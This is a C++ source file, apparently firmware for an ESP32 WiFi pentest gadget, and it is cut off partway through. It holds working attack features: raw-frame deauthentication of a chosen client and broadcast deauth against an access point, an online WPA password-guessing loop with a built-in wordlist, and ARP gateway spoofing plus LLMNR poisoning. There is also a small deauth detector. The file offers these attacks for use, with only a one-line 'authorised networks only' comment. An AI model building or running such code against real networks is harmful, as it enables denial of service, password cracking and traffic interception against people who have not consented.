// fx_wifi.cpp — extra WiFi features (DEMRCAN2), native feature-screen style.
//   • FxProbe   : passive probe-request logger (reveals SSIDs devices look for)
//   • FxTDeauth : targeted client deauth (scan AP -> find clients -> kick one)
// Authorised networks only.

#include "config.h"
#include "icon.h"
#include "shared.h"
#include "fxui.h"
#include "KeyboardUI.h"
#include <SD.h>
#include <WiFi.h>
#include <WiFiUdp.h>
#include "esp_wifi.h"

// reuse the project's working raw-frame sender (bypasses the self-MAC TX check)
namespace Deauther { extern void wsl_bypasser_send_raw_frame(const uint8_t* frame, int size); }

#define C_BG   BLACK
#define C_TXT  UI_TEXT
#define C_GRN  GREEN
#define C_ORA  ORANGE
#define C_RED  RED
#define C_GRY  GRAY

static void macStr(const uint8_t* m, char* out) {
  snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
}

// Shared boxed chrome for the terminal-style WiFi screens: a one-line "Status" panel
// over an "Activity" log panel, matching the nRF / SubGHz look. Returns the log top Y.
static int wifiFrame(const char* title, const char* mode, uint16_t col) {
  Fx::header(title, false, col);
  Fx::panel("Status", 4, 56, 232, 26, C_GRY);    // below the header title (y44)
  Fx::kv("Mode", mode ? mode : "-", 68, C_GRY, C_ORA);
  int top = 90;
  Fx::panel("Activity", 4, top, 232, Fx::bottom() - top - 4, C_GRY);
  Fx::termReset(top + 12);
  return top + 12;
}

// ════════════════════════ Probe-request logger ════════════════════════
namespace FxProbe {

struct Entry { char ssid[33]; uint8_t mac[6]; };
static const int RING = 24;
static volatile int rHead = 0, rTail = 0;
static Entry ring[RING];
static uint8_t ch = 1;
static uint32_t lastHop = 0;
static bool frame = false;
static uint32_t total = 0;

// promiscuous RX: capture probe-request (subtype 0x40) SSIDs
static void IRAM_ATTR cb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* fr = p->payload;
  if (fr[0] != 0x40) return;                 // probe request
  // SSID tag starts at byte 24: [tag=0][len][ssid...]
  if (p->rx_ctrl.sig_len < 26) return;
  uint8_t slen = fr[25];
  if (fr[24] != 0x00 || slen == 0 || slen > 32) return;   // skip broadcast/wildcard
  if (26 + slen > p->rx_ctrl.sig_len) return;
  int nx = (rHead + 1) % RING;
  if (nx == rTail) return;                   // ring full, drop
  Entry& e = ring[rHead];
  memcpy(e.ssid, fr + 26, slen); e.ssid[slen] = 0;
  memcpy(e.mac, fr + 10, 6);                 // addr2 = source STA
  rHead = nx;
}

static void startSniff() {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(&cb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

void setup() {
  rHead = rTail = 0; total = 0; frame = false; ch = 1; lastHop = 0;
  feature_exit_requested = false;
  setTouchButtonInputEnabled(true);
  startSniff();
}

void loop() {
  maintainTouchNavBar();
  if (!frame) {
    wifiFrame("Probe Logger", "remembered SSIDs", C_GRN);
    Fx::nav(nullptr, nullptr, "Exit", nullptr, nullptr);
    frame = true;
  }
  // channel hop to catch probes everywhere
  if (millis() - lastHop > 350) {
    ch = (ch % 13) + 1;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    lastHop = millis();
  }
  // drain ring -> terminal
  while (rTail != rHead) {
    Entry e = ring[rTail];
    rTail = (rTail + 1) % RING;
    total++;
    char mc[18]; macStr(e.mac, mc);
    char line[64];
    snprintf(line, sizeof(line), "%s -> %s", mc, e.ssid);
    Fx::termLine(line, C_GRN);
  }
  if (featureExitButtonPressed()) { feature_exit_requested = true; }
  delay(12);
}

void exit() {
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
}

}  // namespace FxProbe

// ════════════════════════ Targeted client deauth ════════════════════════
namespace FxTDeauth {

enum State { ST_SCAN, ST_PICKAP, ST_SNIFF, ST_RUN };
static State st = ST_SCAN;

struct Ap { char ssid[33]; uint8_t bssid[6]; uint8_t ch; int8_t rssi; };
static const int MAXAP = 24;
static Ap aps[MAXAP];
static int nAp = 0, cursor = 0, viewTop = 0;
static bool needList = true;

static uint8_t tBssid[6];
static uint8_t tCh = 1;
static char    tSsid[25];

// discovered clients of the target AP
static const int MAXCL = 16;
static uint8_t clients[MAXCL][6];
static volatile int nCl = 0;
static int clCursor = 0;
static bool sniffFrame = false;
static uint32_t lastClDraw = 0;

static uint8_t victim[6];
static bool runFrame = false;
static uint32_t txCount = 0, lastTx = 0, lastLog = 0;

static bool isGroup(const uint8_t* m) { return (m[0] & 0x01); }
static bool macEq(const uint8_t* a, const uint8_t* b) { return memcmp(a, b, 6) == 0; }

// promiscuous RX: collect STA MACs seen talking to the target BSSID
static void IRAM_ATTR cb(void* buf, wifi_promiscuous_pkt_type_t type) {
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* fr = p->payload;
  uint8_t ftype = fr[0] & 0x0C;              // 0x08 = data
  if (ftype != 0x08) return;
  const uint8_t* a1 = fr + 4;                // addr1
  const uint8_t* a2 = fr + 10;               // addr2
  const uint8_t* a3 = fr + 16;               // addr3 (bssid in most data frames)
  const uint8_t* client = nullptr;
  if (macEq(a1, tBssid) && !isGroup(a2)) client = a2;         // from AP's cell, STA=a2
  else if (macEq(a2, tBssid) && !isGroup(a1)) client = a1;    // to AP, STA=a1
  else if (macEq(a3, tBssid) && !isGroup(a2) && !macEq(a2, tBssid)) client = a2;
  if (!client || isGroup(client) || macEq(client, tBssid)) return;
  for (int i = 0; i < nCl; i++) if (macEq(clients[i], client)) return;  // dup
  if (nCl < MAXCL) { memcpy(clients[nCl], client, 6); nCl++; }
}

// ── scan ──
static void doScan() {
  Fx::header("Targeted Deauth", false, C_GRN);
  Fx::centerText("scanning...", 120, C_TXT);
  Fx::nav(nullptr, nullptr, "Exit", nullptr, nullptr);
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);   // clear any monitor callback a prior feature left
  WiFi.mode(WIFI_OFF);                        // hard reset the radio (Probe Logger leaves it off/monitor)
  delay(60);
  WiFi.disconnect(false, true);
  WiFi.mode(WIFI_STA);
  delay(250);
  int n = WiFi.scanNetworks(false, true);
  if (n <= 0) { delay(500); n = WiFi.scanNetworks(false, true); }
  nAp = 0;
  for (int i = 0; i < n && nAp < MAXAP; i++) {
    String s = WiFi.SSID(i);
    if (s.length() == 0) s = "<hidden>";
    s.toCharArray(aps[nAp].ssid, sizeof(aps[nAp].ssid));
    memcpy(aps[nAp].bssid, WiFi.BSSID(i), 6);
    aps[nAp].ch = WiFi.channel(i);
    aps[nAp].rssi = WiFi.RSSI(i);
    nAp++;
  }
  WiFi.scanDelete();
  cursor = 0; viewTop = 0; st = ST_PICKAP; needList = true;
}

static void drawApList() {
  Fx::header("Pick target AP:", true, C_GRN);
  const int rowH = 22, top = 66;
  int rows = (Fx::bottom() - top) / rowH; if (rows < 1) rows = 1;
  if (nAp == 0) {
    Fx::centerText("no networks - Back", top + 10, C_ORA);
    Fx::nav(nullptr, nullptr, "Exit", nullptr, nullptr);
    needList = false; return;
  }
  if (cursor < viewTop) viewTop = cursor;
  if (cursor >= viewTop + rows) viewTop = cursor - rows + 1;
  tft.setTextFont(1); tft.setTextSize(1);
  for (int r = 0; r < rows; r++) {
    int i = viewTop + r, y = top + r * rowH;
    tft.fillRect(0, y, 240, rowH, C_BG);
    if (i >= nAp) continue;
    bool sel = (i == cursor);
    char ssid[16]; strncpy(ssid, aps[i].ssid, 11); ssid[11] = 0;
    if (strlen(aps[i].ssid) > 11) strcat(ssid, "...");
    char buf[48];
    snprintf(buf, sizeof(buf), "%02d: %-15s %3d Ch%2d", i + 1, ssid, aps[i].rssi, aps[i].ch);
    tft.setCursor(2, y);  tft.setTextColor(sel ? C_ORA : C_BG, C_BG); tft.print(sel ? ">" : " ");
    tft.setCursor(10, y); tft.setTextColor(sel ? C_ORA : C_TXT, C_BG); tft.print(buf);
  }
  Fx::nav(nullptr, "Down", "Exit", "Up", "Select");
  needList = false;
}

static void startSniff() {
  memcpy(tBssid, aps[cursor].bssid, 6);
  tCh = aps[cursor].ch;
  strncpy(tSsid, aps[cursor].ssid, sizeof(tSsid));
  nCl = 0; clCursor = 0; sniffFrame = false;
  WiFi.mode(WIFI_STA); WiFi.disconnect();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(&cb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(tCh, WIFI_SECOND_CHAN_NONE);
  st = ST_SNIFF;
}

static void drawClients() {
  Fx::header("Clients (RIGHT=deauth)", false, C_GRN);
  tft.setTextFont(1); tft.setTextSize(1);
  tft.setTextColor(C_GRY, C_BG); tft.setCursor(5, 44); tft.print(tSsid);
  const int top = 66, rowH = 14;
  int shown = nCl;
  if (shown == 0) {
    tft.setTextColor(C_TXT, C_BG); tft.setCursor(5, top); tft.print("[*] listening for clients...");
  }
  for (int i = 0; i < shown; i++) {
    int y = top + i * rowH;
    if (y + rowH > Fx::bottom()) break;
    bool sel = (i == clCursor);
    char mc[18]; macStr(clients[i], mc);
    tft.fillRect(0, y, 240, rowH, C_BG);
    tft.setCursor(5, y);
    tft.setTextColor(sel ? C_ORA : C_TXT, C_BG);
    tft.print(sel ? "> " : "  "); tft.print(mc);
  }
  Fx::nav("Back", "Down", "Exit", "Up", "Deauth");
}

// craft + send one deauth (reason 7) dst<-src bssid
static void sendDeauth(const uint8_t* dst, const uint8_t* src, const uint8_t* bssid) {
  uint8_t f[26] = {0xC0, 0x00, 0x00, 0x00,
                   0,0,0,0,0,0, 0,0,0,0,0,0, 0,0,0,0,0,0,
                   0x00, 0x00, 0x07, 0x00};
  memcpy(f + 4, dst, 6);
  memcpy(f + 10, src, 6);
  memcpy(f + 16, bssid, 6);
  Deauther::wsl_bypasser_send_raw_frame(f, 26);
}

static void startRun() {
  memcpy(victim, clients[clCursor], 6);
  txCount = 0; lastTx = 0; lastLog = 0; runFrame = false;
  esp_wifi_set_promiscuous(false);           // stop sniffing while blasting
  WiFi.mode(WIFI_AP);                         // AP iface for raw TX (WIFI_IF_AP)
  esp_wifi_set_channel(tCh, WIFI_SECOND_CHAN_NONE);
  st = ST_RUN;
}

void setup() {
  st = ST_SCAN;
  feature_exit_requested = false;
  setTouchButtonInputEnabled(true);
}

void loop() {
  maintainTouchNavBar();
  switch (st) {
    case ST_SCAN:
      doScan();
      break;

    case ST_PICKAP:
      if (needList) drawApList();
      if (isButtonPressedEdge(BTN_UP))    { if (cursor > 0) { cursor--; needList = true; } }
      if (isButtonPressedEdge(BTN_DOWN))  { if (cursor < nAp - 1) { cursor++; needList = true; } }
      if (isButtonPressedEdge(BTN_RIGHT)) { if (nAp > 0) startSniff(); }
      if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
      delay(15);
      break;

    case ST_SNIFF:
      if (!sniffFrame) { drawClients(); sniffFrame = true; lastClDraw = millis(); }
      if (millis() - lastClDraw > 500) { drawClients(); lastClDraw = millis(); }
      if (isButtonPressedEdge(BTN_UP))    { if (clCursor > 0) clCursor--; sniffFrame = false; }
      if (isButtonPressedEdge(BTN_DOWN))  { if (clCursor < nCl - 1) clCursor++; sniffFrame = false; }
      if (isButtonPressedEdge(BTN_RIGHT)) { if (nCl > 0) startRun(); }
      if (isButtonPressedEdge(BTN_LEFT))  { esp_wifi_set_promiscuous(false); st = ST_PICKAP; needList = true; }
      if (featureExitButtonPressed())     feature_exit_requested = true;
      delay(12);
      break;

    case ST_RUN:
      if (!runFrame) {
        char mc[18]; macStr(victim, mc);
        wifiFrame("Deauthing client", mc, C_RED);
        Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
        runFrame = true;
      }
      if (millis() - lastTx > 3) {             // blast both directions
        sendDeauth(victim, tBssid, tBssid);    // client <- AP
        sendDeauth(tBssid, victim, tBssid);    // AP <- client
        txCount += 2; lastTx = millis();
      }
      if (millis() - lastLog > 300) {
        char l[40]; snprintf(l, sizeof(l), "[>] deauth sent  (%lu)", (unsigned long)txCount);
        Fx::termLine(l, C_RED);
        lastLog = millis();
      }
      if (isButtonPressedEdge(BTN_LEFT)) { startSniff(); }   // back to client list
      if (featureExitButtonPressed())    feature_exit_requested = true;
      delay(4);
      break;
  }
}

void exit() {
  esp_wifi_set_promiscuous(false);
  WiFi.scanDelete();
  WiFi.mode(WIFI_OFF);
}

}  // namespace FxTDeauth

// ════════════════════ shared AP picker (page-3 features) ════════════════════
namespace WPick {
struct Ap { char ssid[33]; uint8_t bssid[6]; uint8_t ch; int32_t rssi; bool open; };
static const int MAXAP = 32;
static Ap aps[MAXAP];
static int nAp = 0, cur = 0, top = 0;
static bool need = true;

static void scan(const char* title) {
  Fx::header(title, false, C_GRN);
  Fx::centerText("scanning...", 120, C_TXT);
  Fx::nav(nullptr, nullptr, "Exit", nullptr, nullptr);
  esp_wifi_set_promiscuous(false);           // leave any sniffer mode a prior feature set
  WiFi.disconnect(false, true);
  WiFi.mode(WIFI_STA);
  delay(200);                                // let the STA interface come up before scanning
  int n = WiFi.scanNetworks(false, true);
  if (n <= 0) { delay(450); n = WiFi.scanNetworks(false, true); }   // retry once if radio wasn't ready
  nAp = 0;
  for (int i = 0; i < n && nAp < MAXAP; i++) {
    String s = WiFi.SSID(i);
    if (s.length() == 0) s = "<hidden>";
    s.toCharArray(aps[nAp].ssid, sizeof(aps[nAp].ssid));
    memcpy(aps[nAp].bssid, WiFi.BSSID(i), 6);
    aps[nAp].ch = WiFi.channel(i);
    aps[nAp].rssi = WiFi.RSSI(i);
    aps[nAp].open = (WiFi.encryptionType(i) == WIFI_AUTH_OPEN);
    nAp++;
  }
  WiFi.scanDelete();
  cur = 0; top = 0; need = true;
}

static void draw(const char* title) {
  Fx::header(title, true, C_GRN);
  const int rowH = 22, topY = 66;
  int rows = (Fx::bottom() - topY) / rowH; if (rows < 1) rows = 1;
  if (nAp == 0) {
    Fx::centerText("no networks - Exit", topY + 10, C_ORA);
    Fx::nav(nullptr, nullptr, "Exit", nullptr, "Rescan");
    need = false; return;
  }
  if (cur < top) top = cur;
  if (cur >= top + rows) top = cur - rows + 1;
  tft.setTextFont(1); tft.setTextSize(1);
  for (int r = 0; r < rows; r++) {
    int i = top + r, y = topY + r * rowH;
    tft.fillRect(0, y, 240, rowH, C_BG);
    if (i >= nAp) continue;
    bool sel = (i == cur);
    char ssid[14]; strncpy(ssid, aps[i].ssid, 10); ssid[10] = 0;
    if (strlen(aps[i].ssid) > 10) strcat(ssid, "..");
    char buf[48];
    snprintf(buf, sizeof(buf), "%02d:%-12s %c Ch%2d", i + 1, ssid, aps[i].open ? 'o' : '*', aps[i].ch);
    tft.setCursor(2, y);  tft.setTextColor(sel ? C_ORA : C_BG, C_BG); tft.print(sel ? ">" : " ");
    tft.setCursor(10, y); tft.setTextColor(sel ? C_ORA : C_TXT, C_BG); tft.print(buf);
  }
  Fx::nav(nullptr, "Down", "Exit", "Up", "Select");
  need = false;
}
static void up()   { if (cur > 0) { cur--; need = true; } }
static void down() { if (cur < nAp - 1) { cur++; need = true; } }
}  // namespace WPick

// file-level deauth frame sender (reason 7)
static void wifiSendDeauth(const uint8_t* dst, const uint8_t* src, const uint8_t* bssid) {
  uint8_t f[26] = {0xC0, 0x00, 0x00, 0x00,
                   0,0,0,0,0,0, 0,0,0,0,0,0, 0,0,0,0,0,0,
                   0x00, 0x00, 0x07, 0x00};
  memcpy(f + 4, dst, 6);
  memcpy(f + 10, src, 6);
  memcpy(f + 16, bssid, 6);
  Deauther::wsl_bypasser_send_raw_frame(f, 26);
}

// ════════════════════════ Deauth Shield (detector) ════════════════════════
namespace FxDeauthShield {
static volatile uint32_t hits = 0;
static volatile uint8_t  lastSrc[6];
static volatile uint8_t  lastCh = 1;
static uint8_t  ch = 1;
static uint32_t lastHop = 0, lastUi = 0, shown = 0;
static bool frame = false;

static void IRAM_ATTR cb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* fr = p->payload;
  uint8_t sub = fr[0];
  if (sub == 0xC0 || sub == 0xA0) {            // deauth / disassoc
    hits++;
    for (int i = 0; i < 6; i++) lastSrc[i] = fr[10 + i];
    lastCh = ch;
  }
}
void setup() {
  hits = 0; shown = 0; ch = 1; frame = false; lastHop = lastUi = 0;
  feature_exit_requested = false; setTouchButtonInputEnabled(true);
  WiFi.mode(WIFI_STA); WiFi.disconnect();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(&cb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}
void loop() {
  maintainTouchNavBar();
  if (!frame) {
    wifiFrame("Deauth Shield", "detecting deauth", C_GRN);
    Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
    frame = true;
  }
  if (millis() - lastHop > 300) {
    ch++; if (ch > 13) ch = 1;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    lastHop = millis();
  }
  if (hits != shown && millis() - lastUi > 150) {
    uint8_t s[6]; for (int i = 0; i < 6; i++) s[i] = lastSrc[i];
    char mc[18]; macStr(s, mc);
    const char* vend = ouiVendor(s);
    char l[44]; snprintf(l, sizeof(l), "[!] deauth #%lu ch%u", (unsigned long)hits, (unsigned)lastCh);
    Fx::termLine(l, C_RED);
    Fx::termLine(String("    src ") + mc + " (" + vend + ")", C_ORA);
    sdLogLine("deauth", String(mc) + " ch" + (int)lastCh + " " + vend);
    shown = hits; lastUi = millis();
  }
  if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
  delay(4);
}
void exit() { esp_wifi_set_promiscuous(false); WiFi.mode(WIFI_OFF); }
}  // namespace FxDeauthShield

// ════════════════════════ Deauth Broadcast (AP DoS) ════════════════════════
namespace FxDeauthBcast {
enum { S_SCAN, S_PICK, S_RUN };
static int st = S_SCAN;
static uint32_t txc = 0, lastTx = 0, lastLog = 0;
static bool rframe = false;
void setup() { st = S_SCAN; feature_exit_requested = false; setTouchButtonInputEnabled(true); }
void loop() {
  maintainTouchNavBar();
  if (st == S_SCAN) { WPick::scan("Deauth Broadcast"); st = S_PICK; }
  else if (st == S_PICK) {
    if (WPick::need) WPick::draw("Pick AP (broadcast):");
    if (isButtonPressedEdge(BTN_UP))   WPick::up();
    if (isButtonPressedEdge(BTN_DOWN)) WPick::down();
    if (isButtonPressedEdge(BTN_RIGHT)) {
      if (WPick::nAp > 0) {
        esp_wifi_set_promiscuous(false);
        WiFi.mode(WIFI_AP);
        esp_wifi_set_channel(WPick::aps[WPick::cur].ch, WIFI_SECOND_CHAN_NONE);
        txc = 0; rframe = false; st = S_RUN;
      } else { WPick::scan("Deauth Broadcast"); }
    }
    if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
    delay(15);
  } else {   // S_RUN
    if (!rframe) {
      Fx::header("Deauth Broadcast", false, C_RED);
      Fx::leftText(WPick::aps[WPick::cur].ssid, 56, C_GRY);
      Fx::termReset(72);
      Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
      rframe = true;
    }
    if (millis() - lastTx > 3) {
      uint8_t bc[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
      wifiSendDeauth(bc, WPick::aps[WPick::cur].bssid, WPick::aps[WPick::cur].bssid);
      txc++; lastTx = millis();
    }
    if (millis() - lastLog > 300) {
      char l[40]; snprintf(l, sizeof(l), "[>] bcast deauth (%lu)", (unsigned long)txc);
      Fx::termLine(l, C_RED); lastLog = millis();
    }
    if (isButtonPressedEdge(BTN_LEFT)) { WiFi.mode(WIFI_STA); WPick::need = true; st = S_SCAN; }
    if (featureExitButtonPressed()) feature_exit_requested = true;
    delay(4);
  }
}
void exit() { esp_wifi_set_promiscuous(false); WiFi.scanDelete(); WiFi.mode(WIFI_OFF); }
}  // namespace FxDeauthBcast

// ════════════════════════ WPA Dict (online wordlist) ════════════════════════
namespace FxWpaDict {
enum { S_SCAN, S_PICK, S_RUN, S_DONE };
static int st = S_SCAN;
// WPA needs >= 8 chars. Common + Turkish defaults — edit/extend as needed.
static const char* WORDS[] = {
  "12345678", "123456789", "1234567890", "password", "qwerty123", "11111111",
  "00000000", "1234512345", "superonline", "ttnetwifi", "internet1", "wifi1234",
  "password1", "abcd1234", "aaaaaaaa", "turkiye1", "istanbul", "ankara06",
  "87654321", "changeme1" };
static const int NW = sizeof(WORDS) / sizeof(WORDS[0]);
static int idx = 0;
static uint32_t tryStart = 0;
static bool rframe = false;
static File s_wl; static bool s_useSd = false; static String s_pw;
// next candidate password: streamed from SD /wordlist.txt if present, else built-in
static bool wpaNext() {
  if (s_useSd) {
    while (s_wl.available()) { String ln = s_wl.readStringUntil('\n'); ln.trim(); if (ln.length() >= 8) { s_pw = ln; return true; } }
    return false;
  }
  if (idx < NW) { s_pw = WORDS[idx]; return true; }
  return false;
}
static void startTry() {
  WiFi.disconnect(true); delay(40);
  WiFi.begin(WPick::aps[WPick::cur].ssid, s_pw.c_str());
  tryStart = millis();
}
void setup() { st = S_SCAN; feature_exit_requested = false; setTouchButtonInputEnabled(true); }
void loop() {
  maintainTouchNavBar();
  switch (st) {
    case S_SCAN: WPick::scan("WPA Dict"); st = S_PICK; break;
    case S_PICK:
      if (WPick::need) WPick::draw("Pick AP (WPA dict):");
      if (isButtonPressedEdge(BTN_UP))   WPick::up();
      if (isButtonPressedEdge(BTN_DOWN)) WPick::down();
      if (isButtonPressedEdge(BTN_RIGHT)) {
        if (WPick::nAp > 0) {
          WiFi.mode(WIFI_STA);
          idx = 0; rframe = false;
          wifiFrame("WPA Dict", WPick::aps[WPick::cur].ssid, C_ORA);
          Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
          rframe = true;
          restoreSdAfterSharedSpi();
          s_wl = SD.open("/wordlist.txt", FILE_READ);
          s_useSd = (bool)s_wl;
          Fx::termLine(s_useSd ? "[*] SD /wordlist.txt" : "[*] built-in list", C_TXT);
          if (!wpaNext()) { st = S_DONE; } else { startTry(); st = S_RUN; }
        }
      }
      if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
      delay(15);
      break;
    case S_RUN: {
      wl_status_t wl = (wl_status_t)WiFi.status();
      if (wl == WL_CONNECTED) {
        char l[56]; snprintf(l, sizeof(l), "[+] PASSWORD: %s", s_pw.c_str());
        Fx::termLine(l, C_GRN);
        if (s_useSd) s_wl.close();
        st = S_DONE; break;
      }
      if (millis() - tryStart > 7000 || wl == WL_CONNECT_FAILED || wl == WL_NO_SSID_AVAIL) {
        char l[56]; snprintf(l, sizeof(l), "[-] %s", s_pw.c_str());
        Fx::termLine(l, C_GRY);
        idx++;
        if (!wpaNext()) { Fx::termLine("[!] wordlist exhausted", C_ORA); if (s_useSd) s_wl.close(); st = S_DONE; }
        else startTry();
      }
      if (isButtonPressedEdge(BTN_LEFT)) { WiFi.disconnect(true); WPick::need = true; st = S_SCAN; }
      if (featureExitButtonPressed()) feature_exit_requested = true;
      delay(20);
      break;
    }
    case S_DONE:
      if (isButtonPressedEdge(BTN_LEFT)) { WiFi.disconnect(true); WPick::need = true; st = S_SCAN; }
      if (isButtonPressedEdge(BTN_RIGHT) || featureExitButtonPressed()) feature_exit_requested = true;
      delay(20);
      break;
  }
}
void exit() { WiFi.disconnect(true); WiFi.mode(WIFI_OFF); }
}  // namespace FxWpaDict

// ════════════════════ LAN Poison (ARP + LLMNR, open nets) ════════════════════
// Joins an OPEN AP, answers LLMNR name queries with our IP, and broadcasts
// gratuitous ARP claiming to be the gateway. Authorised networks only.
namespace FxLanPoison {
enum { S_SCAN, S_PICK, S_CONN, S_RUN };
static int st = S_SCAN;
static WiFiUDP udp;
static uint32_t lastArp = 0, lastUi = 0, connStart = 0;
static uint32_t arpCount = 0, llmnrCount = 0;
static bool rframe = false;
static IPAddress ourIp, gwIp;
static uint8_t apBssid[6] = {0};

// Gratuitous ARP (gateway spoof) wrapped in an 802.11 data frame (ToDS) and sent
// with esp_wifi_80211_tx — portable across cores (no esp_wifi_internal.h needed).
static void sendGratArp() {
  uint8_t mac[6]; esp_wifi_get_mac(WIFI_IF_STA, mac);
  uint8_t fr[64]; int n = 0;
  // 802.11 data header, ToDS=1 (STA -> AP)
  fr[0] = 0x08; fr[1] = 0x01; fr[2] = 0x00; fr[3] = 0x00;
  memcpy(fr + 4, apBssid, 6);          // addr1 = BSSID
  memcpy(fr + 10, mac, 6);             // addr2 = source (us)
  memset(fr + 16, 0xFF, 6);            // addr3 = destination = broadcast
  fr[22] = 0x00; fr[23] = 0x00;        // seq
  n = 24;
  // LLC/SNAP + ethertype ARP
  const uint8_t snap[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x08, 0x06};
  memcpy(fr + n, snap, 8); n += 8;
  // ARP reply payload (28 bytes)
  fr[n++] = 0x00; fr[n++] = 0x01;      // HW ethernet
  fr[n++] = 0x08; fr[n++] = 0x00;      // proto IPv4
  fr[n++] = 6; fr[n++] = 4;
  fr[n++] = 0x00; fr[n++] = 0x02;      // opcode reply
  memcpy(fr + n, mac, 6); n += 6;      // sender MAC = us
  fr[n++] = gwIp[0]; fr[n++] = gwIp[1]; fr[n++] = gwIp[2]; fr[n++] = gwIp[3]; // sender IP = gateway
  memset(fr + n, 0xFF, 6); n += 6;     // target MAC = broadcast
  fr[n++] = 255; fr[n++] = 255; fr[n++] = 255; fr[n++] = 255;                 // target IP
  if (esp_wifi_80211_tx(WIFI_IF_STA, fr, n, false) == ESP_OK) arpCount++;
}

static void handleLlmnr() {
  uint8_t buf[256];
  int n = udp.read(buf, sizeof(buf));
  if (n < 13) return;
  // Build a response: copy header, set QR+AA, 1 answer (A record = our IP).
  // Question starts at offset 12 (QNAME..0 QTYPE(2) QCLASS(2)).
  int qend = 12;
  while (qend < n && buf[qend] != 0) qend += buf[qend] + 1;
  qend += 1;                            // null label
  int qfields = qend + 4;               // + QTYPE + QCLASS
  if (qfields > n) return;
  uint8_t resp[320];
  int m = 0;
  resp[m++] = buf[0]; resp[m++] = buf[1];        // ID
  resp[m++] = 0x80; resp[m++] = 0x00;            // flags: QR=1
  resp[m++] = 0x00; resp[m++] = 0x01;            // QDCOUNT=1
  resp[m++] = 0x00; resp[m++] = 0x01;            // ANCOUNT=1
  resp[m++] = 0x00; resp[m++] = 0x00;            // NSCOUNT
  resp[m++] = 0x00; resp[m++] = 0x00;            // ARCOUNT
  for (int i = 12; i < qfields && m < (int)sizeof(resp); i++) resp[m++] = buf[i];   // question echo
  resp[m++] = 0xC0; resp[m++] = 0x0C;            // name ptr -> offset 12
  resp[m++] = 0x00; resp[m++] = 0x01;            // TYPE A
  resp[m++] = 0x00; resp[m++] = 0x01;            // CLASS IN
  resp[m++] = 0x00; resp[m++] = 0x00; resp[m++] = 0x00; resp[m++] = 0x1E;  // TTL 30
  resp[m++] = 0x00; resp[m++] = 0x04;            // RDLENGTH 4
  resp[m++] = ourIp[0]; resp[m++] = ourIp[1]; resp[m++] = ourIp[2]; resp[m++] = ourIp[3];
  udp.beginPacket(udp.remoteIP(), udp.remotePort());
  udp.write(resp, m);
  udp.endPacket();
  llmnrCount++;
}

void setup() { st = S_SCAN; feature_exit_requested = false; setTouchButtonInputEnabled(true); }
void loop() {
  maintainTouchNavBar();
  switch (st) {
    case S_SCAN: WPick::scan("LAN Poison"); st = S_PICK; break;
    case S_PICK:
      if (WPick::need) WPick::draw("Pick AP (o=open):");
      if (isButtonPressedEdge(BTN_UP))   WPick::up();
      if (isButtonPressedEdge(BTN_DOWN)) WPick::down();
      if (isButtonPressedEdge(BTN_RIGHT)) {
        if (WPick::nAp > 0) {
          esp_wifi_set_promiscuous(false);
          WiFi.mode(WIFI_STA);
          if (WPick::aps[WPick::cur].open) {
            WiFi.begin(WPick::aps[WPick::cur].ssid);
            connStart = millis(); rframe = false; st = S_CONN;
          } else {
            // Secured AP: get the password via the on-screen keyboard
            // (works with touch AND the physical buttons).
            OnScreenKeyboardConfig cfg;
            cfg.titleLine1 = "WiFi password";
            cfg.titleLine2 = WPick::aps[WPick::cur].ssid;
            osKeyboardUseStandardLayout(cfg);
            cfg.maxLen = 63;
            cfg.shuffleNames = nullptr;
            cfg.shuffleCount = 0;
            cfg.buttonsY = 195;
            cfg.backLabel = "Back";
            cfg.middleLabel = nullptr;
            cfg.okLabel = "Join";
            cfg.enableShuffle = false;
            cfg.requireNonEmpty = true;
            cfg.emptyErrorMsg = "Password required!";
            OnScreenKeyboardResult r = showOnScreenKeyboard(cfg, "");
            resetTouchNavHeldState();
            if (r.accepted) {
              WiFi.begin(WPick::aps[WPick::cur].ssid, r.text.c_str());
              connStart = millis(); rframe = false; st = S_CONN;
            } else {
              WPick::need = true;   // cancelled -> back to AP list
            }
          }
        }
      }
      if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
      delay(15);
      break;
    case S_CONN:
      if (!rframe) {
        wifiFrame("LAN Poison", "connecting...", C_ORA);
        Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
        rframe = true;
      }
      if (WiFi.status() == WL_CONNECTED) {
        ourIp = WiFi.localIP(); gwIp = WiFi.gatewayIP();
        { uint8_t* b = WiFi.BSSID(); if (b) memcpy(apBssid, b, 6); }
